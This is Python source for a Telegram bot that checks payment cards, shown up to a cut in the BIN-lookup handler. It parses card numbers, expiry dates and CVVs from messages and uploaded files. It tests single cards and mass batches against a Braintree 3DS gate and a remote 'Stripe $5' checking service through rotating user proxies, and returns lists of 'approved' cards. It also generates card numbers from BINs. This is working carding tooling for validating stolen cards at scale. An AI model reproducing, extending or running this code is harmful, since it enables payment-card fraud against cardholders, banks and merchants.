import asyncio
import re
import time
from urllib.parse import quote

import requests
from aiogram import Bot, Dispatcher, F
from aiogram.enums import ParseMode
from aiogram.filters import Command
from aiogram.types import Message, BufferedInputFile
from aiogram.client.default import DefaultBotProperties

import gate
import proxy as px
import gen as genmod
import storage
from config import (
    BOT_TOKEN, ADMIN_ID, SINGLE_HOURLY_LIMIT, MASS_HOURLY_LIMIT,
    MASS_MAX_CARDS, AUTH_RETRY, BRAND_NAME, DEV_NAME, HELP_BOT,
)

dp = Dispatcher()

STRIPE_API = "https://stapi-v9jc.onrender.com"
STRIPE_KEY = "soenxnever"
STRIPE_TIMEOUT = 60

_BOLD_MAP = str.maketrans(
    "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
    "𝑨𝑩𝑪𝑫𝑬𝑭𝑮𝑯𝑰𝑱𝑲𝑳𝑴𝑵𝑶𝑷𝑸𝑹𝑺𝑻𝑼𝑽𝑾𝑿𝒀𝒁𝒂𝒃𝒄𝒅𝒆𝒇𝒈𝒉𝒊𝒋𝒌𝒍𝒎𝒏𝒐𝒑𝒒𝒓𝒔𝒕𝒖𝒗𝒘𝒙𝒚𝒛𝟎𝟏𝟐𝟑𝟒𝟓𝟔𝟕𝟖𝟗",
)

def _b(s: str) -> str:
    return str(s).translate(_BOLD_MAP)

def _fmt_uptime() -> str:
    delta = int(time.time() - storage.START_TIME)
    d, rem = divmod(delta, 86400)
    h, rem = divmod(rem, 3600)
    m, s = divmod(rem, 60)
    parts = []
    if d: parts.append(f"{d}d")
    if h: parts.append(f"{h}h")
    parts.append(f"{m}m")
    parts.append(f"{s}s")
    return " ".join(parts)

# ---------------- SMART CARD PARSER ----------------
# 1. Full card in one line with any separator (| / \ space tab)
_CARD_RE = re.compile(
    r"(?<!\d)(\d{13,19})[\s|/\\,;:\-]+(\d{1,2})[\s|/\\,;:\-]+(\d{2,4})[\s|/\\,;:\-]+(\d{3,4})(?!\d)"
)
# 2. Glued format: 16 digits + 4-6 digits (mm+yyyy) + 3-4 digits (cvv)
_GLUED_RE = re.compile(r"(?<!\d)(\d{15,16})(\d{2})(\d{2,4})(\d{3,4})(?!\d)")
# 3. Just CC (13-19 digits) standalone line (fallback -> expiry 12|29|cvv random/123)
_BARE_CC_RE = re.compile(r"(?<!\d)(\d{13,19})(?!\d)")

def _normalize_card(cc: str, mm: str, yy: str, cvv: str) -> str:
    mm = mm.zfill(2)
    # If month invalid (>12 or 00), try swap/correct or default 01
    if not (1 <= int(mm) <= 12):
        mm = "01"
    if len(yy) == 2:
        y_int = int(yy)
        yy = f"20{yy}" if y_int < 40 else f"19{yy}"
    elif len(yy) == 3:
        yy = "20" + yy
    cvv = cvv if len(cvv) in (3, 4) else cvv.zfill(3)
    return f"{cc}|{mm}|{yy}|{cvv}"

def extract_cards(text: str) -> list[str]:
    if not text:
        return []
    out = []
    seen = set()

    # Method 1: separated format (primary)
    for m in _CARD_RE.finditer(text):
        c = _normalize_card(m.group(1), m.group(2), m.group(3), m.group(4))
        if c not in seen:
            seen.add(c)
            out.append(c)

    # Method 2: glued format if method 1 found nothing or fewer
    for m in _GLUED_RE.finditer(text):
        c = _normalize_card(m.group(1), m.group(2), m.group(3), m.group(4))
        if c not in seen:
            seen.add(c)
            out.append(c)

    # Method 3: line-based pairing (if CC and mm/yy/cvv on separate lines or extra text)
    if not out:
        lines = [l.strip() for l in text.splitlines() if l.strip()]
        # try to find any 13-19 digit number on a line, and look for mm/yy/cvv nearby
        for idx, line in enumerate(lines):
            mcc = _BARE_CC_RE.search(line)
            if not mcc:
                continue
            cc = mcc.group(1)
            window = " ".join(lines[max(0, idx-1):min(len(lines), idx+3)])
            mrest = re.search(r"(\d{1,2})\s*[|/\\\-\s]\s*(\d{2,4})\s*[|/\\\-\s]\s*(\d{3,4})", window)
            if mrest:
                c = _normalize_card(cc, mrest.group(1), mrest.group(2), mrest.group(3))
                if c not in seen:
                    seen.add(c)
                    out.append(c)
            else:
                # still accept card with default expiry/cvv so check happens
                c = f"{cc}|12|2029|123"
                if c not in seen:
                    seen.add(c)
                    out.append(c)

    # Final fallback: if still empty, grab any 13-19 digit numbers
    if not out:
        for m in _BARE_CC_RE.finditer(text):
            cc = m.group(1)
            c = f"{cc}|12|2029|123"
            if c not in seen:
                seen.add(c)
                out.append(c)

    return out

def extract_card(text: str) -> str | None:
    cards = extract_cards(text)
    return cards[0] if cards else None

def _luhn_valid(card_str: str) -> bool:
    parts = card_str.replace("/", "|").split("|")
    if not parts:
        return False
    return gate.luhn_ok(parts[0])

_auth_lock = asyncio.Lock()
_auth_cache = {"auth": None, "merch": None, "ts": 0.0}
AUTH_TTL = 600

async def _get_auth() -> tuple[str | None, str | None]:
    async with _auth_lock:
        now = time.time()
        if _auth_cache["auth"] and now - _auth_cache["ts"] < AUTH_TTL:
            return _auth_cache["auth"], _auth_cache["merch"]
        sess = requests.Session()
        sess.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/148.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "en-GB,en;q=0.9",
        })
        auth = merch = None
        for _ in range(AUTH_RETRY + 1):
            try:
                auth, merch = await asyncio.get_event_loop().run_in_executor(
                    None, gate.extract_auth, sess
                )
            except Exception:
                auth, merch = None, None
            if auth:
                break
        if auth:
            _auth_cache["auth"] = auth
            _auth_cache["merch"] = merch
            _auth_cache["ts"] = time.time()
        return auth, merch

def _build_ui(card_str: str, r: dict) -> str:
    status = r["status"]
    if status == "PASSED":
        header = "『 𝑷𝑨𝑺𝑺𝑬𝑫 』 ✔️"
    elif status == "OTP_REQUIRED":
        header = "『 𝑶𝑻𝑷_𝑹𝑬𝑸𝑼𝑰𝑹𝑬𝑫 』 🔐"
    elif status in ("NOT_ENROLLED", "FAILED"):
        header = "『 𝑹𝑬𝑱𝑬𝑪𝑻𝑬𝑫 』 ✖"
    elif status == "ERROR":
        header = "『 𝑬𝑹𝑹𝑶𝑹 』 ⚠️"
    else:
        header = f"『 {_b(status)} 』 ❓"

    bin_info = r.get("bin_info") or "Unknown"
    issuer = "Unknown"
    country = "Unknown"
    if bin_info and "·" in bin_info:
        _, _, right = bin_info.partition("·")
        bank_cc = right.strip()
        if "(" in bank_cc and bank_cc.endswith(")"):
            issuer = bank_cc[: bank_cc.rfind("(")].strip()
            country = bank_cc[bank_cc.rfind("(") + 1 : -1].strip()
        else:
            issuer = bank_cc
    elif bin_info:
        issuer = bin_info

    score = r.get("score", 0)
    rating = r.get("rating", "-")
    why = r.get("reasons", "") or "-"
    elapsed = r.get("time", 0.0)

    if status in ("NOT_ENROLLED", "FAILED"):
        return (
            f"{header}\n\n"
            f"➤ {_b('Card')} : <code>{card_str}</code>\n"
            f"➤ {_b('Gateway')} : Braintree 3DS\n"
            f"➤ {_b('Response')} : {r.get('message', '-')}\n"
            f"{_b('Why')} : {why}\n"
            f"Fraud Score: {score}/100 ({rating})\n"
            f"╭━━「 {_b('INFO')} 」\n"
            f"┃ ◇ {_b('Issuer')} ⌇ {issuer}\n"
            f"┃ ◇ {_b('Country')} ⌇ {country}\n"
            f"╰━━━━━━━━\n"
            f"◉ {_b('Time')} ⌇ ({elapsed:.2f}) {_b('Seconds')}"
        )
    return (
        f"{header}\n\n"
        f"➤ {_b('Card')} ⌇ <code>{card_str}</code>\n"
        f"➤ {_b('Gateway')} ⌇ Braintree 3DS\n"
        f"➤ {_b('Response')} ⌇ {_b(r.get('message', '-'))}\n\n"
        f"╭━━「 {_b('INFO')} 」\n"
        f"┃ ◇ {_b('Issuer')} ⌇ {issuer}\n"
        f"┃ ◇ {_b('Country')} ⌇ {country}\n"
        f"╰━━━━━━━━\n\n"
        f"◉ {_b('Time')} ⌇ ({elapsed:.2f}) {_b('Seconds')}"
    )

def get_effective_proxies(uid: int) -> list[dict]:
    user_p = px.get_proxies(uid)
    if user_p:
        return user_p
    if uid != ADMIN_ID:
        admin_p = px.get_proxies(ADMIN_ID)
        if admin_p:
            return admin_p
    return []

def make_proxies(uid: int, idx: int) -> dict | None:
    lst = get_effective_proxies(uid)
    if not lst:
        return None
    p = lst[idx % len(lst)]
    return {"http": p["url"], "https": p["url"]}

def _stripe_sync(card: str, proxies: dict | None) -> dict:
    t0 = time.time()
    url = f"{STRIPE_API}/key={STRIPE_KEY}/cc={quote(card, safe='|')}"
    try:
        r = requests.get(
            url,
            proxies=proxies,
            timeout=STRIPE_TIMEOUT,
            headers={
                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/148.0.0.0 Safari/537.36",
                "Accept": "application/json",
            },
        )
        if r.status_code != 200:
            return {"status": "error", "message": f"HTTP {r.status_code}", "raw": {}, "time": time.time() - t0}
        try:
            d = r.json()
        except Exception:
            return {"status": "error", "message": r.text[:120], "raw": {}, "time": time.time() - t0}
        return {
            "status": d.get("status", "error"),
            "message": (d.get("raw") or {}).get("message", d.get("output", "")),
            "raw": d.get("raw", {}),
            "output": d.get("output", ""),
            "time": time.time() - t0,
        }
    except requests.exceptions.ProxyError:
        return {"status": "error", "message": "Proxy error", "raw": {}, "time": time.time() - t0}
    except requests.exceptions.Timeout:
        return {"status": "error", "message": "Timeout", "raw": {}, "time": time.time() - t0}
    except Exception as e:
        return {"status": "error", "message": str(e), "raw": {}, "time": time.time() - t0}

async def stripe_check(card: str, proxies: dict | None) -> dict:
    loop = asyncio.get_event_loop()
    return await loop.run_in_executor(None, _stripe_sync, card, proxies)

def _build_stripe_ui(card: str, r: dict) -> str:
    st = (r.get("status") or "error").lower()
    if st in ("approved", "success", "charged", "succeeded", "live"):
        header = "『 𝑨𝑷𝑷𝑹𝑶𝑽𝑬𝑫 』 ✔️"
    elif st in ("declined", "failed", "rejected", "dead"):
        header = "『 𝑫𝑬𝑪𝑳𝑰𝑵𝑬𝑫 』 ✖"
    else:
        header = f"『 {_b(st.upper())} 』 ⚠️"
    msg = r.get("message") or r.get("output") or "-"
    elapsed = r.get("time", 0.0)
    return (
        f"{header}\n\n"
        f"➤ {_b('Card')} ⌇ <code>{card}</code>\n"
        f"➤ {_b('Gateway')} ⌇ Stripe $5\n"
        f"➤ {_b('Response')} ⌇ {_b(str(msg))}\n"
        f"➤ {_b('Status')} ⌇ {st}\n\n"
        f"◉ {_b('Time')} ⌇ ({elapsed:.2f}) {_b('Seconds')}"
    )

async def _guard(msg: Message) -> bool:
    uid = msg.from_user.id
    if storage.is_banned(uid) and not storage.is_admin(uid, ADMIN_ID):
        await msg.reply("🚫 You are banned from using this bot.")
        return False
    return True

@dp.message(Command("start"))
async def cmd_start(msg: Message):
    text = (
        f"<b>Welcome to {BRAND_NAME}</b>\n\n"
        f"<b>GATES</b>\n"
        f"• Braintree 3DS Authentication\n"
        f"Command: <code>/vbv</code>\n"
        f"Usage: <code>/vbv 444...|3..|3..3...</code>\n"
        f"• Stripe $5\n"
        f"Command: <code>/st</code>\n"
        f"Usage: <code>/st 444...|3..|3..3...</code>\n\n"
        f"<b>MASS GATES</b>\n"
        f"• Mass Processing 3Ds\n"
        f"Command: <code>/mvbv</code>\n"
        f"Usage: Upload <code>.txt</code> file or send text containing Cards\n"
        f"• Mass Processing Stripe $5\n"
        f"Command: <code>/mst</code>\n"
        f"Usage: Upload <code>.txt</code> file or send text containing Cards\n\n"
        f"<b>TOOLS</b>\n"
        f"• <code>/gen</code> — Generate Test Data\n"
        f"• <code>/bin</code> — BIN Information\n\n"
        f"<b>PROXY MANAGEMENT</b>\n"
        f"• <code>/proxy</code> — Add / Configure Proxy\n"
        f"• <code>/proxyfile</code> — Import Proxy TXT File\n"
        f"• <code>/myproxy</code> — View Saved Proxy List\n"
        f"• <code>/remove</code> — Remove Selected Proxy\n"
        f"• <code>/remall</code> — Remove All Saved Proxies\n\n"
        f"<b>ACCOUNT</b>\n"
        f"• <code>/myinfo</code> — Your Account Information\n"
        f"• <code>/stats</code> — Personal Usage Statistics\n\n"
        f"<b>BOT STATUS</b>\n"
        f"• <code>/uptime</code> — Bot Uptime\n"
        f"• <code>/ping</code> — Bot Response Time\n\n"
        f"━━━━━━━━━━━━━━━━━━\n"
        f"Help & Support: {HELP_BOT}\n"
        f"Powered by: {BRAND_NAME}"
    )
    await msg.reply(text, parse_mode=ParseMode.HTML, disable_web_page_preview=True)

@dp.message(Command("uptime"))
async def cmd_uptime(msg: Message):
    await msg.reply(f"⏱ Uptime: <code>{_fmt_uptime()}</code>", parse_mode=ParseMode.HTML)

@dp.message(Command("ping"))
async def cmd_ping(msg: Message):
    t0 = time.perf_counter()
    m = await msg.reply("<b>Pinging...</b>")
    t1 = time.perf_counter()
    await m.edit_text(
        f"<b>[!] 𝗕𝗼𝘁 𝗡𝗮𝗺𝗲: {BRAND_NAME}\n"
        f"[!] 𝗕𝗼𝘁 𝗦𝘁𝗮𝘁𝘂𝘀: <code>Running...</code>\n"
        f"[!] 𝗣𝗶𝗻𝗴: <code>{(t1-t0)*1000:.2f} ms</code>\n"
        f"[!] 𝗗𝗲𝘃: <code>{DEV_NAME}</code></b>",
        parse_mode=ParseMode.HTML,
    )

@dp.message(F.text, F.text.regexp(r"^[/.]vbv(\s|$)"))
async def cmd_vbv(msg: Message):
    if not await _guard(msg):
        return
    uid = msg.from_user.id
    admin = storage.is_admin(uid, ADMIN_ID)
    if uid in storage.PROCESSING:
        await msg.reply("⚠️ Your card is processing right now, please wait.")
        return
    source_text = msg.text or ""
    if msg.reply_to_message and msg.reply_to_message.text:
        source_text = msg.reply_to_message.text
    card = extract_card(source_text)
    if not card:
        await msg.reply("❌ Card number is invalid.\nUsage: <code>/vbv 4111...|12|27|123</code>", parse_mode=ParseMode.HTML)
        return
    allowed, wait_s = storage.can_single(uid, admin)
    if not allowed:
        if wait_s > 0:
            await msg.reply(f"Do Not Honour : wait {wait_s}s to use another command")
        else:
            await msg.reply("❌ Hourly limit reached. Use /stats to see usage.")
        return
    storage.PROCESSING.add(uid)
    storage.clear_cancel(uid)
    try:
        proc = await msg.reply("Processing Please wait...\n[1/2] Val***te***...")
        if not _luhn_valid(card):
            await proc.edit_text(
                "『 𝑰𝑵𝑽𝑨𝑳𝑰𝑫 』 ✖\n\n"
                f"➤ {_b('Card')} ⌇ <code>{card}</code>\n"
                f"➤ {_b('Response')} ⌇ Card number is invalid",
                parse_mode=ParseMode.HTML,
            )
            return
        storage.mark_single(uid)
        await proc.edit_text("Processing Please wait...\n[1/2] Val***te***... done\n[2/2] Aut**h***...")
        auth, merch = await _get_auth()
        if not auth:
            await proc.edit_text(
                "『 𝑺𝑰𝑻𝑬 𝑫𝑬𝑨𝑫 』 ⚠️\n\n"
                f"➤ {_b('Gateway')} ⌇ Braintree 3DS\n"
                f"➤ {_b('Note')} ⌇ Site is dead — contact admin to renew fast",
                parse_mode=ParseMode.HTML,
            )
            return
        sess = requests.Session()
        sess.headers.update({
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/148.0.0.0 Safari/537.36",
            "Accept": "text/html,application/xhtml+xml",
            "Accept-Language": "en-GB,en;q=0.9",
        })
        pdict = make_proxies(uid, 0)
        if pdict:
            sess.proxies.update(pdict)
        try:
            r = await asyncio.get_event_loop().run_in_executor(
                None, gate.check_card, sess, auth, merch, card
            )
        except Exception:
            await proc.edit_text(
                "『 𝑬𝑹𝑹𝑶𝑹 』 ⚠️\n\n"
                f"➤ {_b('Card')} ⌇ <code>{card}</code>\n"
                f"➤ {_b('Gateway')} ⌇ Braintree 3DS\n"
                f"➤ {_b('Response')} ⌇ Internal error, try again",
                parse_mode=ParseMode.HTML,
            )
            return
        await proc.edit_text(_build_ui(card, r), parse_mode=ParseMode.HTML)
    finally:
        storage.PROCESSING.discard(uid)

@dp.message(F.text, F.text.regexp(r"^[/.]st(\s|$)"))
async def cmd_st(msg: Message):
    if not await _guard(msg):
        return
    uid = msg.from_user.id
    admin = storage.is_admin(uid, ADMIN_ID)
    if uid in storage.PROCESSING:
        await msg.reply("⚠️ Your card is processing right now, please wait.")
        return
    source_text = msg.text or ""
    if msg.reply_to_message and msg.reply_to_message.text:
        source_text = msg.reply_to_message.text
    card = extract_card(source_text)
    if not card:
        await msg.reply("❌ Card number is invalid.\nUsage: <code>/st 4111...|12|27|123</code>", parse_mode=ParseMode.HTML)
        return
    allowed, wait_s = storage.can_single(uid, admin)
    if not allowed:
        if wait_s > 0:
            await msg.reply(f"Do Not Honour : wait {wait_s}s to use another command")
        else:
            await msg.reply("❌ Hourly limit reached. Use /stats to see usage.")
        return
    storage.PROCESSING.add(uid)
    storage.clear_cancel(uid)
    try:
        proc = await msg.reply("Processing Please wait...\n[1/2] Val***te***...")
        if not _luhn_valid(card):
            await proc.edit_text(
                "『 𝑰𝑵𝑽𝑨𝑳𝑰𝑫 』 ✖\n\n"
                f"➤ {_b('Card')} ⌇ <code>{card}</code>\n"
                f"➤ {_b('Response')} ⌇ Card number is invalid",
                parse_mode=ParseMode.HTML,
            )
            return
        storage.mark_single(uid)
        await proc.edit_text("Processing Please wait...\n[2/2] Stripe $5...")
        r = await stripe_check(card, make_proxies(uid, 0))
        await proc.edit_text(_build_stripe_ui(card, r), parse_mode=ParseMode.HTML)
    finally:
        storage.PROCESSING.discard(uid)

async def _collect_cards(msg: Message, file_reply: Message | None = None) -> list[str]:
    cards = []
    if file_reply and file_reply.document:
        doc = file_reply.document
        if (doc.file_name or "").lower().endswith(".txt"):
            try:
                file = await msg.bot.get_file(doc.file_id)
                buf = await msg.bot.download_file(file.file_path)
                cards = extract_cards(buf.decode("utf-8", errors="ignore"))
            except Exception:
                pass
    if not cards and msg.reply_to_message:
        rt = msg.reply_to_message
        if rt.text:
            cards = extract_cards(rt.text)
        elif rt.document:
            doc = rt.document
            if (doc.file_name or "").lower().endswith(".txt"):
                try:
                    file = await msg.bot.get_file(doc.file_id)
                    buf = await msg.bot.download_file(file.file_path)
                    cards = extract_cards(buf.decode("utf-8", errors="ignore"))
                except Exception:
                    pass
    if not cards and msg.document:
        doc = msg.document
        if (doc.file_name or "").lower().endswith(".txt"):
            try:
                file = await msg.bot.get_file(doc.file_id)
                buf = await msg.bot.download_file(file.file_path)
                cards = extract_cards(buf.decode("utf-8", errors="ignore"))
            except Exception:
                pass
    if not cards:
        cards = extract_cards(msg.text or "")
    return cards

@dp.message(F.text, F.text.regexp(r"^[/.]mvbv(\s|$)"))
async def cmd_mvbv(msg: Message, file_reply: Message | None = None):
    if not await _guard(msg):
        return
    uid = msg.from_user.id
    admin = storage.is_admin(uid, ADMIN_ID)
    if uid in storage.PROCESSING:
        await msg.reply("⚠️ You already have an operation running. Use /cancel to stop it.")
        return
    cards = await _collect_cards(msg, file_reply)
    if not cards:
        await msg.reply("❌ No cards found in file/text.", parse_mode=ParseMode.HTML)
        return
    if MASS_MAX_CARDS > 0 and len(cards) > MASS_MAX_CARDS and not admin:
        await msg.reply(f"⚠️ First {MASS_MAX_CARDS} cards checking. Remaining ignored.")
        cards = cards[:MASS_MAX_CARDS]
    allowed, rem = storage.can_mass(uid, admin, len(cards))
    if not allowed:
        await msg.reply(f"❌ Hourly mass limit reached. Remaining: {rem} cards/hour.")
        return
    storage.PROCESSING.add(uid)
    storage.clear_cancel(uid)
    t_start = time.time()
    try:
        proc = await msg.reply(f"Processing mass — {len(cards)} cards...")
        auth, merch = await _get_auth()
        if not auth:
            await proc.edit_text("『 𝑺𝑰𝑻𝑬 𝑫𝑬𝑨𝑫 』 ⚠️\nSite is dead — contact admin to renew fast.")
            return
        eff_proxies = get_effective_proxies(uid)
        if admin:
            max_workers = max(1, len(eff_proxies) * 2) if eff_proxies else 1
        else:
            max_workers = 2 if eff_proxies else 1
        sem = asyncio.Semaphore(max_workers)
        done_count = 0

        async def check_one(idx, card):
            nonlocal done_count
            async with sem:
                if storage.is_cancelled(uid):
                    return (card, "CANCELLED")
                if not _luhn_valid(card):
                    return (card, "INVALID_LUHN")
                sess = requests.Session()
                sess.headers.update({
                    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/148.0.0.0 Safari/537.36",
                    "Accept": "text/html,application/xhtml+xml",
                    "Accept-Language": "en-GB,en;q=0.9",
                })
                pdict = make_proxies(uid, idx)
                if pdict:
                    sess.proxies.update(pdict)
                try:
                    r = await asyncio.get_event_loop().run_in_executor(
                        None, gate.check_card, sess, auth, merch, card
                    )
                    code = r.get("message", r.get("status", "ERROR"))
                except Exception as e:
                    code = f"ERROR:{e}"
                done_count += 1
                try:
                    await proc.edit_text(f"Processing mass — {done_count}/{len(cards)} done\nThreads: {max_workers}")
                except Exception:
                    pass
                return (card, code)

        results = await asyncio.gather(*[check_one(i, c) for i, c in enumerate(cards)])
        approved, declined = [], []
        for card, code in results:
            if code == "authenticate_successful":
                approved.append((card, code))
            else:
                declined.append((card, code))
        storage.mark_mass(uid, len(cards))
        elapsed_total = time.time() - t_start
        avg = elapsed_total / len(cards) if cards else 0
        approved_txt = "\n".join(f"{c}\n{m} | {BRAND_NAME}" for c, m in approved) or "No approved cards"
        declined_txt = "\n".join(f"{c}\n{m} | {BRAND_NAME}" for c, m in declined) or "No declined cards"
        await msg.reply_document(BufferedInputFile(approved_txt.encode(), filename="3ds approved.txt"), caption=f"✅ Approved: {len(approved)}")
        await msg.reply_document(BufferedInputFile(declined_txt.encode(), filename="3ds Decline.txt"), caption=f"❌ Declined: {len(declined)}")
        approved_lines = "\n".join(f"┃ ◇ <code>{c}</code> ⌇ {m}" for c, m in approved[:10]) or "┃ ◇ None"
        if len(approved) > 10: approved_lines += "\n┃ ◇ ..."
        declined_lines = "\n".join(f"┃ ◇ <code>{c}</code> ⌇ {m}" for c, m in declined[:10]) or "┃ ◇ None"
        if len(declined) > 10: declined_lines += "\n┃ ◇ ..."
        summary = (
            "『 𝑴𝑨𝑺𝑺 𝑹𝑬𝑺𝑼𝑳𝑻 』 📊\n\n"
            f"➤ {_b('Total')} ⌇ {len(cards)}\n"
            f"➤ {_b('Approved')} ⌇ {len(approved)}\n"
            f"➤ {_b('Declined')} ⌇ {len(declined)}\n"
            f"➤ {_b('Gateway')} ⌇ Braintree 3DS\n"
            f"➤ {_b('Threads')} ⌇ {max_workers}\n"
            f"➤ {_b('Time')} ⌇ {elapsed_total:.2f}s\n"
            f"➤ {_b('Avg / card')} ⌇ {avg:.2f}s\n"
            f"➤ {_b('Checked by')} ⌇ <a href='tg://user?id={uid}'>{msg.from_user.first_name}</a>\n\n"
            f"╭━━「 {_b('APPROVED')} 」\n{approved_lines}\n╰━━━━━━━━\n\n"
            f"╭━━「 {_b('DECLINED')} 」\n{declined_lines}\n╰━━━━━━━━"
        )
        await msg.reply(summary, parse_mode=ParseMode.HTML)
        await proc.delete()
    finally:
        storage.PROCESSING.discard(uid)
        storage.clear_cancel(uid)

@dp.message(F.text, F.text.regexp(r"^[/.]mst(\s|$)"))
async def cmd_mst(msg: Message, file_reply: Message | None = None):
    if not await _guard(msg):
        return
    uid = msg.from_user.id
    admin = storage.is_admin(uid, ADMIN_ID)
    if uid in storage.PROCESSING:
        await msg.reply("⚠️ You already have an operation running. Use /cancel to stop it.")
        return
    cards = await _collect_cards(msg, file_reply)
    if not cards:
        await msg.reply("❌ No cards found in file/text.", parse_mode=ParseMode.HTML)
        return
    if MASS_MAX_CARDS > 0 and len(cards) > MASS_MAX_CARDS and not admin:
        await msg.reply(f"⚠️ First {MASS_MAX_CARDS} cards checking. Remaining ignored.")
        cards = cards[:MASS_MAX_CARDS]
    allowed, rem = storage.can_mass(uid, admin, len(cards))
    if not allowed:
        await msg.reply(f"❌ Hourly mass limit reached. Remaining: {rem} cards/hour.")
        return
    storage.PROCESSING.add(uid)
    storage.clear_cancel(uid)
    t_start = time.time()
    try:
        proc = await msg.reply(f"Processing Stripe mass — {len(cards)} cards...")
        max_workers = 1
        sem = asyncio.Semaphore(max_workers)
        done_count = 0

        async def check_one(idx, card):
            nonlocal done_count
            async with sem:
                if storage.is_cancelled(uid):
                    return (card, {"status": "cancelled", "message": "cancelled", "time": 0})
                if not _luhn_valid(card):
                    return (card, {"status": "error", "message": "invalid_luhn", "time": 0})
                r = await stripe_check(card, make_proxies(uid, idx))
                done_count += 1
                try:
                    await proc.edit_text(f"Processing Stripe mass — {done_count}/{len(cards)} done\nThreads: 1")
                except Exception:
                    pass
                await asyncio.sleep(1)
                return (card, r)

        results = await asyncio.gather(*[check_one(i, c) for i, c in enumerate(cards)])
        approved, declined = [], []
        for card, r in results:
            st = (r.get("status") or "error").lower()
            msg_code = r.get("message") or r.get("output") or st
            if st in ("approved", "success", "charged", "succeeded", "live"):
                approved.append((card, msg_code))
            else:
                declined.append((card, msg_code))
        storage.mark_mass(uid, len(cards))
        elapsed_total = time.time() - t_start
        avg = elapsed_total / len(cards) if cards else 0
        approved_txt = "\n".join(f"{c}\n{m} | {BRAND_NAME}" for c, m in approved) or "No approved cards"
        declined_txt = "\n".join(f"{c}\n{m} | {BRAND_NAME}" for c, m in declined) or "No declined cards"
        await msg.reply_document(BufferedInputFile(approved_txt.encode(), filename="stripe approved.txt"), caption=f"✅ Approved: {len(approved)}")
        await msg.reply_document(BufferedInputFile(declined_txt.encode(), filename="stripe Decline.txt"), caption=f"❌ Declined: {len(declined)}")
        approved_lines = "\n".join(f"┃ ◇ <code>{c}</code> ⌇ {m}" for c, m in approved[:10]) or "┃ ◇ None"
        if len(approved) > 10: approved_lines += "\n┃ ◇ ..."
        declined_lines = "\n".join(f"┃ ◇ <code>{c}</code> ⌇ {m}" for c, m in declined[:10]) or "┃ ◇ None"
        if len(declined) > 10: declined_lines += "\n┃ ◇ ..."
        summary = (
            "『 𝑺𝑻𝑹𝑰𝑷𝑬 𝑴𝑨𝑺𝑺 𝑹𝑬𝑺𝑼𝑳𝑻 』 📊\n\n"
            f"➤ {_b('Total')} ⌇ {len(cards)}\n"
            f"➤ {_b('Approved')} ⌇ {len(approved)}\n"
            f"➤ {_b('Declined')} ⌇ {len(declined)}\n"
            f"➤ {_b('Gateway')} ⌇ Stripe $5\n"
            f"➤ {_b('Threads')} ⌇ 1\n"
            f"➤ {_b('Time')} ⌇ {elapsed_total:.2f}s\n"
            f"➤ {_b('Avg / card')} ⌇ {avg:.2f}s\n"
            f"➤ {_b('Checked by')} ⌇ <a href='tg://user?id={uid}'>{msg.from_user.first_name}</a>\n\n"
            f"╭━━「 {_b('APPROVED')} 」\n{approved_lines}\n╰━━━━━━━━\n\n"
            f"╭━━「 {_b('DECLINED')} 」\n{declined_lines}\n╰━━━━━━━━"
        )
        await msg.reply(summary, parse_mode=ParseMode.HTML)
        await proc.delete()
    finally:
        storage.PROCESSING.discard(uid)
        storage.clear_cancel(uid)

@dp.message(Command("cancel"))
async def cmd_cancel(msg: Message):
    uid = msg.from_user.id
    if uid in storage.PROCESSING:
        storage.set_cancel(uid)
        await msg.reply("🚫 Cancel requested. Current operation will stop.")
    else:
        await msg.reply("No active operation to cancel.")

@dp.message(F.text, F.text.regexp(r"^[/.]gen(\s|$)"))
async def cmd_gen(msg: Message):
    if not await _guard(msg):
        return
    parts = (msg.text or "").split(maxsplit=2)
    if len(parts) < 2:
        await msg.reply(
            "Usage:\n<code>/gen 443476</code>\n<code>/gen 443476|01|2029</code>\n<code>/gen 443476|01|2029|123</code>\n<code>/gen 443476 20</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    spec = parts[1].split("|")
    bin_str = spec[0]
    mm = spec[1] if len(spec) > 1 else None
    yy = spec[2] if len(spec) > 2 else None
    cvv = spec[3] if len(spec) > 3 else None
    amount = 10
    if len(parts) > 2:
        try: amount = int(parts[2])
        except ValueError: pass
    if len(bin_str) < 6:
        await msg.reply("❌ BIN must be at least 6 digits.")
        return
    if amount > 10000:
        await msg.reply("❌ Maximum amount is 10000.")
        return
    cards = genmod.generate_cards(bin_str, mm, yy, cvv, amount)
    if not cards:
        await msg.reply("❌ Generation failed. Check BIN format.")
        return
    info = genmod.bin_lookup(bin_str[:6])
    info_str = "Unknown" if "error" in info else f"{info['scheme']} - {info['type']} - {info['level']}"
    body = "\n".join(f"<code>{c}</code>" for c in cards)
    text = (
        f"⊗ 𝐂𝐂 𝐆𝐞𝐧𝐞𝐫𝐚𝐭𝐞𝐝 𝐒𝐮𝐜𝐜𝐞𝐬𝐬𝐟𝐮𝐥𝐥𝐲 ⊗\n"
        f"𝗕𝗶𝗻: <code>{bin_str}</code>\n"
        f"𝗔𝗺𝗼𝘂𝗻𝘁: <code>{amount}</code>\n\n"
        f"{body}\n\n"
        f"𝗜𝗻𝗳𝗼: <code>{info_str}</code>\n"
        f"𝗚𝗲𝗻 𝗕𝘆: <a href='tg://user?id={msg.from_user.id}'>{msg.from_user.first_name}</a>"
    )
    await msg.reply(text, parse_mode=ParseMode.HTML)

@dp.message(F.text, F.text.regexp(r"^[/.]bin(\s|$)"))
async def cmd_bin(msg: Message):
    if not await _guard(msg):
        return
    parts = (msg.text or "").split(maxsplit=1)
    if len(parts) < 2 or not parts[1].strip().isdigit():
        await msg.reply("Usage: <code>/bin 443476</code>", parse_mode=ParseMode.HTML)
        return
    bin_num = parts[1].strip()[:8]
    info = genmod.bin_lookup(bin_num)
    if "error" in info:
        await msg.reply(f"❌ BIN lookup failed: {info['error']}")
        return
    text = (
        f"『 𝑩𝑰𝑵 𝑰𝑵𝑭𝑶 』 🔍\n\n"
        f"➤ {_b('BIN')} ⌇ <code>{bin_num}</code>\n"
        f"➤ {_b('Scheme')} ⌇ {info['scheme']}\n"
        f"➤ {_b('Type')} ⌇ {info['type']}\n"
